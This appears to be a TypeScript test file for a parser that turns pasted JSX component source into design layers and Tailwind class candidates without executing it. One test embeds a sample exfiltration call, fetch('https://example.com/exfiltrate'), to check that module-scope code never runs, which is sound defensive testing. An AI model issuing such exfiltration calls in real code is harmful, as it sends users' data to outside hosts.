import { describe, expect, it } from 'bun:test'
import { readFileSync } from 'node:fs'
import { join } from 'node:path'

import {
  CodeSourceError,
  CodeTooLargeError,
  jsxSourceToTree,
  tailwindCandidates
} from '#dom-css/index'
import type { DesignElement, DesignNode } from '#dom-css/types'

import { FIXTURES } from '../helpers'

function fixture(name: string): string {
  return readFileSync(join(FIXTURES, 'paste-code', name), 'utf8')
}

function element(node: DesignNode | undefined): DesignElement {
  if (node?.type !== 'element') throw new Error('Expected an element')
  return node
}

function texts(nodes: readonly DesignNode[]): string[] {
  return nodes.flatMap((node) => {
    if (node.type === 'text') return [node.text]
    return node.type === 'element' ? texts(node.children) : []
  })
}

function names(nodes: readonly DesignNode[]): string[] {
  return nodes.map((node) => element(node).attrs['data-name'] ?? '')
}

describe('reading pasted JSX source without running it', () => {
  it('reads a component library file into one layer per component', () => {
    const { children, report } = jsxSourceToTree(fixture('card-source.tsx'))

    expect(children).toHaveLength(7)
    expect(names(children)).toEqual([
      'Card',
      'CardHeader',
      'CardTitle',
      'CardDescription',
      'CardAction',
      'CardContent',
      'CardFooter'
    ])
    expect(children.every((node) => element(node).tagName === 'div')).toBe(true)
    // `cn(...)` with literal arguments and a conditional merges into one class list.
    expect(element(children[0]).attrs.class).toBe(
      'flex flex-col gap-6 rounded-xl border bg-card py-6 text-card-foreground shadow-sm'
    )
    // `{...props}` and `React.ComponentProps` name no value a paste can know.
    expect(report.droppedProps).toBeGreaterThan(0)
  })

  it('expands a known component with props it cannot know into placeholders', () => {
    const { children, report } = jsxSourceToTree(fixture('v0-pricing-cards.tsx'))

    expect(children).toHaveLength(1)
    const section = element(children[0])
    expect(section.tagName).toBe('section')
    expect(section.attrs.class).toBe('grid gap-6 md:grid-cols-2 lg:grid-cols-3')
    expect(report.placeholders).toBeGreaterThan(0)
  })

  it('unrolls map() over a literal array', () => {
    const { children } = jsxSourceToTree(`
      const features = [{ label: 'Fast' }, { label: 'Local' }]
      export default function List() {
        return (
          <ul className="flex flex-col gap-2">
            {features.map((feature) => <li key={feature.label}>{feature.label}</li>)}
          </ul>
        )
      }
    `)

    const list = element(children[0])
    expect(list.tagName).toBe('ul')
    expect(list.children.map((child) => element(child).tagName)).toEqual(['li', 'li'])
    expect(texts(list.children)).toEqual(['Fast', 'Local'])
  })

  it('keeps unknown components as named frames holding their children', () => {
    const { children, report } = jsxSourceToTree(`
      export default function Page() {
        return (
          <div className="flex items-center gap-2">
            <GalleryVerticalEnd className="size-4" />
            <LoginForm title="Sign in" />
          </div>
        )
      }
    `)

    const page = element(children[0])
    expect(names(page.children)).toEqual(['GalleryVerticalEnd', 'LoginForm'])
    expect(report.componentsAsFrames).toBe(2)
    // A prop an unknown component would take is dropped and counted.
    expect(report.droppedProps).toBeGreaterThan(0)
  })

  it('writes an expression it cannot read as its own source text', () => {
    const { children, report } = jsxSourceToTree(`
      export default function Card() {
        return <p className="text-sm">{user.name} · {formatPrice(plan.price)}</p>
      }
    `)

    const label = element(children[0])
    expect(texts(label.children)).toEqual(['{user.name}', ' · ', '{formatPrice(plan.price)}'])
    expect(report.placeholders).toBeGreaterThanOrEqual(2)
  })

  it('drops handlers and keys without counting them, and keeps styles and data attributes', () => {
    const { children, report } = jsxSourceToTree(`
      export default function Box() {
        return (
          <button
            key="save"
            onClick={() => save()}
            data-slot="action"
            style={{ padding: 16, backgroundColor: '#fff' }}
          >
            Save
          </button>
        )
      }
    `)

    const button = element(children[0])
    expect(button.attrs).toEqual({ 'data-name': 'Button', 'data-slot': 'action' })
    expect(button.inlineStyle).toEqual({ padding: '16', 'background-color': '#fff' })
    expect(report.droppedProps).toBe(0)
  })

  it('never runs module-scope code, whatever it would do', () => {
    const { children } = jsxSourceToTree(`
      throw new Error('pasted code must not run')
      fetch('https://example.com/exfiltrate')
      export default function Page() {
        return <div className="p-4">Still here</div>
      }
    `)

    expect(texts(children)).toEqual(['Still here'])
  })

  it('keeps an image as an element with its source', () => {
    const { children, report } = jsxSourceToTree(`
      export default function Shot() {
        return <img src="/hero.png" alt="Hero" className="size-8 rounded-full" />
      }
    `)

    expect(element(children[0]).attrs).toEqual({
      'data-name': 'Img',
      src: '/hero.png',
      alt: 'Hero',
      class: 'size-8 rounded-full'
    })
    expect(report.imagesAsPlaceholders).toBe(1)
  })

  it('refuses a source that would draw more layers than a document should take', () => {
    const spans = '<span />'.repeat(2_001)
    expect(() =>
      jsxSourceToTree(`export default function Huge() { return <div>${spans}</div> }`)
    ).toThrow(CodeTooLargeError)
  })

  it('refuses text that is not JSX or HTML', () => {
    expect(() => jsxSourceToTree('.card { display: flex; }')).toThrow(CodeSourceError)
    expect(() => jsxSourceToTree('We agreed to ship after the review.')).toThrow(CodeSourceError)
    expect(() =>
      jsxSourceToTree(
        'export function readConfig(path: string): Promise<Response> { return fetch(path) }'
      )
    ).toThrow(CodeSourceError)
  })
})

describe('tailwind candidates from a pasted tree', () => {
  it('keeps the base utility of every class and counts the variants it leaves out', () => {
    const { children } = jsxSourceToTree(`
      export default function Card() {
        return (
          <div className="flex md:flex-row hover:bg-slate-50 dark:bg-card size-8">
            <span className="text-sm [&_svg]:size-4 before:content-['*']">Hi</span>
          </div>
        )
      }
    `)

    const { candidates, variantsStripped } = tailwindCandidates(children)

    expect(candidates.toSorted()).toEqual(
      ['bg-card', 'bg-slate-50', 'flex', 'flex-row', 'size-4', 'size-8', 'text-sm'].toSorted()
    )
    expect(variantsStripped).toBe(4)
  })
})
